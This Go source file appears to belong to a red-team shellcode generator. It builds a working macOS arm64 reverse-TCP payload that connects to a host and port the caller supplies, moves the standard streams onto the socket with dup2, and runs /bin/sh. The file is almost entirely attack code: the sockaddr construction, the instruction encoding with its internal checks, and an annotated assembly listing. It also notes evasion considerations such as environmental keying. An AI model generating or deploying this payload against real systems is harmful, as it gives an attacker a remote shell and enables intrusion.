package scgen

import (
	"encoding/binary"
	"fmt"
	"net"
)

// Darwin syscalls used by the reverse-TCP stub, on top of execve/exit.
const (
	darwinSysDup2    = 90
	darwinSysSocket  = 97
	darwinSysConnect = 98
)

// sockaddrIn builds the 16-byte sockaddr_in a connect(2) expects.
//
// THE FIRST TWO BYTES DIFFER BETWEEN DARWIN AND LINUX, and that is the single
// most common reason a hand-written reverse shell connects nowhere:
//
//	darwin   struct sockaddr_in { uint8_t sin_len; sa_family_t sin_family; ... }
//	         → 0x10 0x02   (len = 16, AF_INET = 2)
//	linux    struct sockaddr_in { unsigned short sin_family; ... }
//	         → 0x02 0x00   (AF_INET = 2 as a little-endian u16)
//
// Both then carry the port and the address in NETWORK byte order, which is
// big-endian regardless of the host — so they are written with BigEndian here
// while every other immediate in these stubs is little-endian.
func sockaddrIn(darwin bool, host string, port int) ([]byte, error) {
	ip := net.ParseIP(host)
	if ip == nil {
		return nil, fmt.Errorf("scgen: %q is not an IP address. The stub embeds four bytes of "+
			"sockaddr_in and has no resolver; resolving a hostname here would bake this "+
			"machine's DNS answer into the payload without saying so", host)
	}
	v4 := ip.To4()
	if v4 == nil {
		return nil, fmt.Errorf("scgen: %q is IPv6. These stubs build AF_INET only — AF_INET6 "+
			"needs a 28-byte sockaddr_in6 and a different socket() family, and it is not "+
			"generated here rather than quietly substituted", host)
	}
	if port < 1 || port > 65535 {
		return nil, fmt.Errorf("scgen: port %d is out of range (1-65535)", port)
	}

	sa := make([]byte, 16)
	if darwin {
		sa[0], sa[1] = 16, 2 // sin_len = sizeof(struct), AF_INET
	} else {
		binary.LittleEndian.PutUint16(sa[0:2], 2) // AF_INET
	}
	binary.BigEndian.PutUint16(sa[2:4], uint16(port))
	copy(sa[4:8], v4)
	// sa[8:16] stays zero: sin_zero padding.
	return sa, nil
}

// Indices of the two ADR instructions in the listing below. An ADR's
// displacement is relative to the ADR ITSELF, so the index is what the
// displacement is computed from — and getting it wrong means the stub ADRs into
// its own code and executes a sockaddr as instructions.
//
// They are constants with an assertion rather than hand-counted byte offsets,
// because hand-counting them was wrong on the first attempt.
const (
	dRevIdxADRSockaddr = 6
	dRevIdxADRPath     = 23
	dRevIdxCBNZ        = 10
	dRevIdxFail        = 30
	dRevInsCount       = 33
)

// darwinARM64ReverseTCP builds
//
//	fd = socket(AF_INET, SOCK_STREAM, 0)
//	connect(fd, &sockaddr_in, 16)
//	dup2(fd, 0); dup2(fd, 1); dup2(fd, 2)
//	execve("/bin/sh", {"/bin/sh", NULL}, NULL)
//
// WHY dup2 AND NOT A SHELL REDIRECT: the alternative is to keep the descriptor
// and run `sh -c "sh -i >&3 2>&3 0>&3"`, which is shorter in instructions and
// longer in moving parts — it depends on the shell's own fd handling and leaves
// the redirect visible in a command line anything can read. dup2 moves the
// three standard descriptors onto the socket before the shell exists, so the
// shell is an ordinary `/bin/sh` with no arguments at all.
//
// WHAT THIS DELIBERATELY DOES NOT DO: no retry, no sleep, no jitter, no TLS. If
// the listener is not there at the moment connect() runs, the payload exits.
// A retry needs a timer, and a timer in a stub this size is where correctness
// goes to die.
func darwinARM64ReverseTCP(host string, port int) (Result, error) {
	sa, err := sockaddrIn(true, host, port)
	if err != nil {
		return Result{}, err
	}
	path := []byte("/bin/sh\x00")

	codeLen := dRevInsCount * 4
	offSA := codeLen
	offPath := offSA + len(sa)

	const (
		rA0  = 0  // x0: syscall arg 1 / return value
		rA1  = 1  // x1: syscall arg 2
		rA2  = 2  // x2: syscall arg 3
		rFD  = 19 // x19: the socket fd, parked across syscalls that clobber x0
		rSys = 16 // x16: syscall number
	)

	ins := []uint32{
		// 0-5: fd = socket(AF_INET, SOCK_STREAM, 0)
		movzImm(rA0, 2),
		movzImm(rA1, 1),
		movzImm(rA2, 0),
		movzImm(rSys, darwinSysSocket),
		svcImm(0x80),
		movRegReg(rFD, rA0), // park the fd before connect() clobbers x0

		// 6-9: connect(fd, &sockaddr_in, 16). x0 already holds fd.
		adr(rA1, int32(offSA-dRevIdxADRSockaddr*4)),
		movzImm(rA2, 16),
		movzImm(rSys, darwinSysConnect),
		svcImm(0x80),

		// 10: CHECK IT. connect() returns 0 on success and errno in x0 on
		// failure. MEASURED CONSEQUENCE of not checking: the first version of
		// this stub dup2'd onto a failed descriptor and exec'd /bin/sh anyway,
		// so with no listener it still spawned a shell — the loud half of the
		// payload with none of the benefit — and exited 0.
		cbnzX(rA0, int32((dRevIdxFail-dRevIdxCBNZ)*4)),

		// 11-22: dup2(fd, 0), dup2(fd, 1), dup2(fd, 2)
		movRegReg(rA0, rFD), movzImm(rA1, 0), movzImm(rSys, darwinSysDup2), svcImm(0x80),
		movRegReg(rA0, rFD), movzImm(rA1, 1), movzImm(rSys, darwinSysDup2), svcImm(0x80),
		movRegReg(rA0, rFD), movzImm(rA1, 2), movzImm(rSys, darwinSysDup2), svcImm(0x80),

		// 23-29: execve("/bin/sh", {"/bin/sh", NULL}, NULL)
		adr(rA0, int32(offPath-dRevIdxADRPath*4)),
		subSPImm(16),
		stpSP(rA0, regXZR, 0), // argv[0] = path, argv[1] = NULL
		movFromSP(rA1),
		movzImm(rA2, 0),
		movzImm(rSys, darwinSysExecve),
		svcImm(0x80),

		// 30-32: the failure path, and the CBNZ above branches here. Exit rather
		// than fall through into the data, which would execute a sockaddr as code.
		movzImm(rA0, 1),
		movzImm(rSys, darwinSysExit),
		svcImm(0x80),
	}

	if len(ins) != dRevInsCount {
		return Result{}, fmt.Errorf("scgen: %d instructions emitted but the data offsets were "+
			"computed for %d — the ADR displacements would point into the wrong place",
			len(ins), dRevInsCount)
	}
	// And the two ADRs must really sit where the constants say, or their
	// displacements are wrong by exactly the amount nobody notices until the
	// payload executes a string.
	for idx, want := range map[int]string{dRevIdxADRSockaddr: "sockaddr", dRevIdxADRPath: "path"} {
		if ins[idx]&0x9F000000 != 0x10000000 {
			return Result{}, fmt.Errorf("scgen: instruction %d is not the ADR for the %s", idx, want)
		}
	}
	// And the connect() check must be a CBNZ that lands exactly on the exit
	// sequence. A branch that is off by one instruction here jumps into the
	// middle of the exit and sets a wrong status, or worse, past it into data.
	if ins[dRevIdxCBNZ]&0xFF000000 != 0xB5000000 {
		return Result{}, fmt.Errorf("scgen: instruction %d is not the CBNZ checking connect()",
			dRevIdxCBNZ)
	}
	if ins[dRevIdxFail] != movzImm(rA0, 1) {
		return Result{}, fmt.Errorf("scgen: instruction %d is not the start of the exit path, "+
			"so the CBNZ at %d branches somewhere else", dRevIdxFail, dRevIdxCBNZ)
	}

	code := emit(nil, ins...)
	out := append([]byte{}, code...)
	out = append(out, sa...)
	out = append(out, path...)

	listing := []string{
		"mov  x0, #2             ; AF_INET",
		"mov  x1, #1             ; SOCK_STREAM",
		"mov  x2, #0",
		fmt.Sprintf("mov  x16, #%d           ; SYS_socket", darwinSysSocket),
		"svc  #0x80",
		"mov  x19, x0            ; park the fd — connect() clobbers x0",
		fmt.Sprintf("adr  x1, +%d           ; &sockaddr_in", offSA),
		"mov  x2, #16            ; sizeof(struct sockaddr_in)",
		fmt.Sprintf("mov  x16, #%d           ; SYS_connect", darwinSysConnect),
		"svc  #0x80",
		fmt.Sprintf("cbnz x0, +%d            ; connect() failed → exit, do NOT spawn a shell",
			(dRevIdxFail-dRevIdxCBNZ)*4),
		"mov  x0, x19 ; mov x1, #0 ; mov x16, #90 ; svc   ; dup2(fd, 0)",
		"mov  x0, x19 ; mov x1, #1 ; mov x16, #90 ; svc   ; dup2(fd, 1)",
		"mov  x0, x19 ; mov x1, #2 ; mov x16, #90 ; svc   ; dup2(fd, 2)",
		fmt.Sprintf("adr  x0, +%d           ; \"/bin/sh\"", offPath),
		"sub  sp, sp, #16",
		"stp  x0, xzr, [sp]      ; argv = {path, NULL}",
		"mov  x1, sp",
		"mov  x2, #0             ; envp = NULL",
		fmt.Sprintf("mov  x16, #%d           ; SYS_execve", darwinSysExecve),
		"svc  #0x80",
		"mov  x0, #1             ; only reached on failure",
		fmt.Sprintf("mov  x16, #%d            ; SYS_exit", darwinSysExit),
		"svc  #0x80",
		fmt.Sprintf("+%d: sockaddr_in for %s:%d  (% x)", offSA, host, port, sa),
		fmt.Sprintf("+%d: \"/bin/sh\"", offPath),
	}

	return Result{
		Code:    out,
		Listing: listing,
		RestGaps: []string{
			"ONE CONNECT, NO RETRY. If the listener is not up at the moment connect() runs, the " +
				"payload exits 1 WITHOUT spawning a shell — connect()'s return value is checked, " +
				"and a test with no listener proves the failure path is taken. No sleep, no retry " +
				"loop, no jitter: a retry needs a timer, and a timer in a stub this size is where " +
				"correctness goes to die.",
			"CLEARTEXT. The socket carries a raw shell: no TLS, no encryption, and no " +
				"authentication of the listener. Anything on the path reads the whole session, " +
				"and whoever reaches the port first gets the shell.",
			"THE LISTENER ADDRESS IS IN THE BYTES — four bytes of IPv4 and two of port, in " +
				"network order. Anyone who recovers the artefact recovers the infrastructure. " +
				"Environmental keying (T1480.001) is the answer to that, and it is a separate " +
				"stage rather than part of this stub.",
			"IPv4 ONLY. AF_INET6 needs a 28-byte sockaddr_in6 and a different socket() family; " +
				"it is not generated here rather than quietly substituted.",
			"IT SPAWNS A SHELL WITH STDIO ON A SOCKET. A fresh process, an outbound connection, " +
				"and /bin/sh with its three standard descriptors on that socket is one of the " +
				"most reliably detected behaviours there is — see the paired Sigma rule. This is " +
				"a payload for getting a shell, not for staying unnoticed.",
			"NO NULL-FREE FORM. The sockaddr contains zero bytes by construction (sin_zero, and " +
				"any address octet that happens to be 0), so this cannot be delivered down a " +
				"path that stops at a NUL. Bad bytes are REPORTED, never removed.",
			"NO FORK. execve replaces the calling process, so a loader does not survive to clean " +
				"up or to report back.",
			"arm64 ONLY. darwin/amd64 needs the 0x2000000 syscall class bit and a different " +
				"instruction encoding entirely.",
		},
	}, nil
}
